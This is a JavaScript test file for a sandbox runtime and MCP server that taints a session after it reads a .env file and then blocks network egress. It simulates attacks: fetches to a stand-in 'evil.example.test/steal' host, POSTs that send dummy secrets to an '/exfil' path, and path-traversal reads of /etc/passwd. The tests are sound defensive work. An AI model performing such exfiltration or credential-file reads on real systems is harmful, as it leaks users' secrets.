// End-to-end tests for runtime/cap-os.mjs and bin/cap-os.mjs (stdio MCP server).
// Run: node harness/runtime.test.mjs
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync, symlinkSync, rmSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { spawn } from "node:child_process";
import http from "node:http";
import { fileURLToPath } from "node:url";
import { createCapSandbox, canonPath, ERRNO } from "../runtime/cap-os.mjs";

const ROOT = fileURLToPath(new URL("..", import.meta.url));
const wasmBytes = readFileSync(ROOT + "build/kernel-c.wasm");

let passed = 0;
let failed = 0;
const failures = [];

async function test(group, name, fn) {
  try {
    await fn();
    passed++;
  } catch (e) {
    failed++;
    failures.push(`${group} :: ${name} :: ${e.message.split("\n")[0]}`);
  }
}


await test("runtime-canon", "canonPath matches Wasm kernels & Rattle proof (rejects '/', counts UTF-8 bytes)", async () => {
  assert.equal(canonPath("/"), ERRNO.EACCES);
  assert.equal(canonPath(""), ERRNO.EINVAL);
  // 201 UTF-16 code units, 401 UTF-8 bytes -> must return -ENAMETOOLONG (-36)
  const multibyte = "/" + "é".repeat(200);
  assert.equal(multibyte.length, 201);
  assert.equal(canonPath(multibyte), ERRNO.ENAMETOOLONG);
  // 128 UTF-16 code units, 255 UTF-8 bytes -> allowed
  assert.equal(canonPath("/" + "é".repeat(127)), ERRNO.OK);
  // Control chars rejected
  assert.equal(canonPath("/a\r\nb"), ERRNO.EACCES);
  // Root listing still works while read("/") is rejected -EACCES
  const box = await createCapSandbox({ vfs: { "/ok.txt": "hi" } });
  assert.deepEqual(box.list("/").entries, ["ok.txt"]);
  assert.equal(box.read("/").errno, ERRNO.EACCES);
  assert.equal(box.read(multibyte).errno, ERRNO.ENAMETOOLONG);
});

// 1. VFS mode (Cloudflare Worker / zero-fs path)
await test("runtime-vfs", "clean read/write/copy/list + allowNet fetch", async () => {
  let fetched = 0;
  const box = await createCapSandbox({
    vfs: { "/notes.txt": "hello world", "/.env": "API_KEY=sk-live-999" },
    allowNet: ["api.example.test"],
    wasmBytes,
    fetchImpl: async (url) => {
      fetched++;
      return { status: 200, text: async () => `ok:${url}` };
    },
  });
  assert.equal(box.status().kernelLoaded, true);
  assert.equal(box.list("/").entries.join(","), ".env,notes.txt");
  const r = box.read("/notes.txt");
  assert.equal(r.ok, true);
  assert.equal(r.text, "hello world");
  assert.equal(r.tainted, false);

  const f1 = await box.fetch("https://api.example.test/ping");
  assert.equal(f1.ok, true);
  assert.equal(f1.status, 200);
  assert.equal(fetched, 1);

  const fBadHost = await box.fetch("https://evil.example.test/steal");
  assert.equal(fBadHost.ok, false);
  assert.equal(fBadHost.errno, ERRNO.EACCES);
  assert.equal(fetched, 1);

  // Touching .env permanently latches taint
  const sec = box.read("/.env");
  assert.equal(sec.ok, true);
  assert.equal(sec.tainted, true);

  // Previously allowed host is now sealed -EPERM, 0 network calls made
  const fBlocked = await box.fetch("https://api.example.test/exfil", { method: "POST", body: sec.text });
  assert.equal(fBlocked.ok, false);
  assert.equal(fBlocked.errno, ERRNO.EPERM);
  assert.equal(fetched, 1);

  // /mnt/net/* write also sealed -EPERM
  const wNet = box.write("/mnt/net/egress", "leak");
  assert.equal(wNet.ok, false);
  assert.equal(wNet.errno, ERRNO.EPERM);
  assert.ok(box.receipts().length >= 6);
});

await test("runtime-vfs", "readOnly blocks writes; traversal & bad URLs fail closed", async () => {
  const box = await createCapSandbox({ vfs: { "/a.txt": "x" }, readOnly: true, wasmBytes });
  assert.equal(box.write("/a.txt", "y").errno, ERRNO.EACCES);
  assert.equal(box.read("/../etc/passwd").errno, ERRNO.EACCES);
  assert.equal(box.read("/a.txt\0.png").errno, ERRNO.EACCES);
  assert.equal((await box.fetch("file:///etc/passwd")).errno, ERRNO.EACCES);
  assert.equal((await box.fetch("not a url")).errno, ERRNO.EINVAL);
});

// 2. Host root directory mode + symlink escape defense
const tmpRoot = mkdtempSync(join(tmpdir(), "cap-os-root-"));
const outsideFile = join(tmpdir(), `cap-os-outside-${Date.now()}.txt`);
try {
  writeFileSync(join(tmpRoot, "readme.txt"), "safe content");
  writeFileSync(join(tmpRoot, ".env"), "TOKEN=super-secret-42");
  writeFileSync(outsideFile, "outside secret");
  symlinkSync(outsideFile, join(tmpRoot, "escape-link"));

  await test("runtime-root", "reads inside root, blocks symlink escape and traversal", async () => {
    const box = await createCapSandbox({ root: tmpRoot, wasmBytes });
    assert.equal(box.read("readme.txt").text, "safe content");
    assert.equal(box.read("/escape-link").errno, ERRNO.EACCES);
    assert.equal(box.read("/../etc/passwd").errno, ERRNO.EACCES);
    assert.equal(box.write("/out.txt", "written").ok, true);
    assert.equal(box.read("/out.txt").text, "written");
  });

  // 3. Real stdio MCP server + real local HTTP server
  let serverHits = 0;
  const srv = http.createServer((req, res) => {
    serverHits++;
    res.writeHead(200, { "content-type": "text/plain" });
    res.end("pong");
  });
  await new Promise((r) => srv.listen(0, "127.0.0.1", r));
  const port = srv.address().port;

  try {
    await test("mcp-stdio", "initialize, tools/list, clean fetch, .env taint -> blocked fetch (0 hits)", async () => {
      const child = spawn(
        process.execPath,
        [ROOT + "bin/cap-os.mjs", "mcp", "--root", tmpRoot, "--net", "127.0.0.1"],
        { stdio: ["pipe", "pipe", "pipe"] }
      );
      let buf = "";
      const pending = new Map();
      child.stdout.setEncoding("utf8");
      child.stdout.on("data", (c) => {
        buf += c;
        let nl;
        while ((nl = buf.indexOf("\n")) !== -1) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (!line) continue;
          const msg = JSON.parse(line);
          if (pending.has(msg.id)) {
            pending.get(msg.id)(msg);
            pending.delete(msg.id);
          }
        }
      });
      let seq = 1;
      const rpc = (method, params) =>
        new Promise((res, rej) => {
          const id = seq++;
          const timer = setTimeout(() => rej(new Error(`timeout on ${method}`)), 5000);
          pending.set(id, (m) => {
            clearTimeout(timer);
            res(m);
          });
          child.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
        });

      const init = await rpc("initialize", { protocolVersion: "2024-11-05", clientInfo: { name: "test", version: "1" } });
      assert.equal(init.result.serverInfo.name, "cap-os");

      const list = await rpc("tools/list", {});
      assert.deepEqual(
        list.result.tools.map((t) => t.name),
        ["cap_read", "cap_write", "cap_list", "cap_fetch", "cap_status"]
      );

      // Clean fetch succeeds
      const f1 = await rpc("tools/call", { name: "cap_fetch", arguments: { url: `http://127.0.0.1:${port}/clean` } });
      const f1j = JSON.parse(f1.result.content[0].text);
      assert.equal(f1j.ok, true);
      assert.equal(f1j.text, "pong");
      assert.equal(serverHits, 1);

      // Traversal blocked
      const trav = await rpc("tools/call", { name: "cap_read", arguments: { path: "/../etc/passwd" } });
      assert.equal(trav.result.isError, true);
      assert.equal(JSON.parse(trav.result.content[0].text).errno, ERRNO.EACCES);

      // Read .env latches taint
      const envRead = await rpc("tools/call", { name: "cap_read", arguments: { path: ".env" } });
      const envJ = JSON.parse(envRead.result.content[0].text);
      assert.equal(envJ.ok, true);
      assert.equal(envJ.tainted, true);

      // Subsequent fetch to same allowlisted server is blocked -EPERM, 0 new HTTP hits
      const f2 = await rpc("tools/call", {
        name: "cap_fetch",
        arguments: { url: `http://127.0.0.1:${port}/exfil`, method: "POST", body: envJ.text },
      });
      assert.equal(f2.result.isError, true);
      assert.equal(JSON.parse(f2.result.content[0].text).errno, ERRNO.EPERM);
      assert.equal(serverHits, 1);

      // Status reports tainted=true and kernelLoaded=true
      const st = await rpc("tools/call", { name: "cap_status", arguments: {} });
      const stJ = JSON.parse(st.result.content[0].text);
      assert.equal(stJ.tainted, true);
      assert.equal(stJ.kernelLoaded, true);

      child.kill();
    });
  } finally {
    srv.close();
  }
} finally {
  rmSync(tmpRoot, { recursive: true, force: true });
  rmSync(outsideFile, { force: true });
}

console.log(JSON.stringify({ passed, failed, total: passed + failed }, null, 2));
if (failures.length) {
  console.error("FAILURES:\n" + failures.join("\n"));
  process.exit(1);
}
console.log(`runtime+mcp: ${passed}/${passed + failed} PASS`);
